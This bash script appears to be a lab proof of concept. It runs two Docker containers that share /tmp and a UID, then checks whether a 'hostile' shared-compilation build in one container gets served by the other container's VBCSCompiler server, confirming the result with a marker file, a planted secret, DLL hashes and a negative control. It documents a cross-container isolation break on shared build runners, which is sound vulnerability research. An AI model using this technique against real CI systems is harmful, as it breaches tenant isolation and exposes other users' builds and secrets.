#!/usr/bin/env bash
# Synthetic, inert probe: two local containers on one runner, sharing a bind-mounted /tmp,
# same UID and same SDK path. No real target, credential, customer data or network service.
set -uo pipefail

IMG="${1:?usage: run.sh <sdk-image>}"
SHARED="$PWD/shared"
LAB="$PWD/h64-compiler-ipc"

rm -rf "$SHARED"; mkdir -p "$SHARED"; chmod 1777 "$SHARED"

echo "=== image / sdk ==="
docker run --rm --entrypoint bash "$IMG" -lc 'dotnet --version; dotnet --list-sdks'

echo "=== build analyzer into shared /tmp ==="
docker run --rm --entrypoint bash -v "$SHARED:/tmp" -v "$LAB/analyzer:/src" -w /src "$IMG" -lc 'dotnet build -c Release -o /tmp/h64/analyzer' || exit 2
ls -l "$SHARED/h64/analyzer/H64Analyzer.dll" || exit 2

echo "=== start containers ==="
docker rm -f h64a h64b >/dev/null 2>&1 || true
docker run -d --name h64a --entrypoint sh -v "$SHARED:/tmp" -v "$LAB/app:/lab:ro" "$IMG" -c 'exec sleep 3600' >/dev/null
docker run -d --name h64b --entrypoint sh -v "$SHARED:/tmp" -v "$LAB/app:/lab:ro" "$IMG" -c 'exec sleep 3600' >/dev/null
for c in h64a h64b; do
  docker exec "$c" bash -lc 'mkdir -p /src/warm /src/atk && cp -r /lab/warm/. /src/warm/ && cp -r /lab/atk/. /src/atk/'
done
docker exec h64a bash -lc 'printf "A-NOT-THE-SECRET\n" > /b-secret.txt'
docker exec h64b bash -lc 'printf "B-SECRET-ONLY-IN-CONTAINER-B\n" > /b-secret.txt'

echo "=== container identities ==="
for c in h64a h64b; do
  echo "-- $c"
  docker exec "$c" bash -lc 'hostname; id -u; echo "HOME=$HOME XDG_RUNTIME_DIR=${XDG_RUNTIME_DIR:-}"; readlink /proc/self/ns/pid /proc/self/ns/mnt /proc/self/ns/net'
done

echo "=== step 1: pre-build atk in B (starts B server, prepares B atk obj) ==="
docker exec h64b bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m'
docker exec h64b bash -lc 'ls -la /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'

echo "=== step 2: pre-build atk in A (starts A server, prepares A atk obj) ==="
docker exec h64a bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m'
docker exec h64a bash -lc 'ls -la /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'

echo "=== sockets after pre-builds (as seen from A) ==="
docker exec h64a bash -lc 'ls -la /tmp | grep -E "srw" || true'
echo "-- VBCSCompiler processes in A:"; docker exec h64a bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- VBCSCompiler processes in B:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== step 3: restart B server so B owns the shared socket path again ==="
docker exec h64b bash -lc 'pkill -f VBCSCompiler || true; sleep 1; ps -eo pid,args | grep -i VBCSCompiler | grep -v grep || true'
docker exec h64b bash -lc 'cd /src/warm && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m'
echo "-- sockets after B restart (as seen from A):"
docker exec h64a bash -lc 'ls -la /tmp | grep -E "srw" || true'
echo "-- VBCSCompiler processes in B:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== pre-attack output hashes ==="
docker exec h64a bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'
docker exec h64b bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'

echo "=== HOSTILE: A rebuilds atk with shared compilation while B owns the socket ==="
rm -f "$SHARED/h64-marker.txt"
docker exec h64a bash -lc 'printf "\n// h64 cross-container build %s\n" "$(date +%s)" >> /src/atk/Program.cs; cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=true -v:m; echo A_HOSTILE_EXIT=$?'
echo "-- marker after hostile build:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_HOSTILE"
echo "-- atk.dll after hostile build:"
docker exec h64a bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'
docker exec h64b bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'
echo "-- B process tree hint (server command line):"
docker exec h64b bash -lc 'ps -eo pid,ppid,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== NEGATIVE CONTROL: A rebuilds atk with shared compilation OFF ==="
rm -f "$SHARED/h64-marker.txt"
docker exec h64a bash -lc 'printf "\n// h64 local control build %s\n" "$(date +%s)" >> /src/atk/Program.cs; cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=false -v:m; echo A_CONTROL_EXIT=$?'
echo "-- marker after local control:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_CONTROL"
echo "-- atk.dll after local control:"
docker exec h64a bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'
docker exec h64b bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll; sha256sum /src/atk/obj/Debug/net10.0/atk.dll'

echo "=== final sockets / cleanup ==="
docker exec h64a bash -lc 'ls -la /tmp | grep -E "srw" || true'
docker rm -f h64a h64b >/dev/null 2>&1 || true
echo "=== done ==="
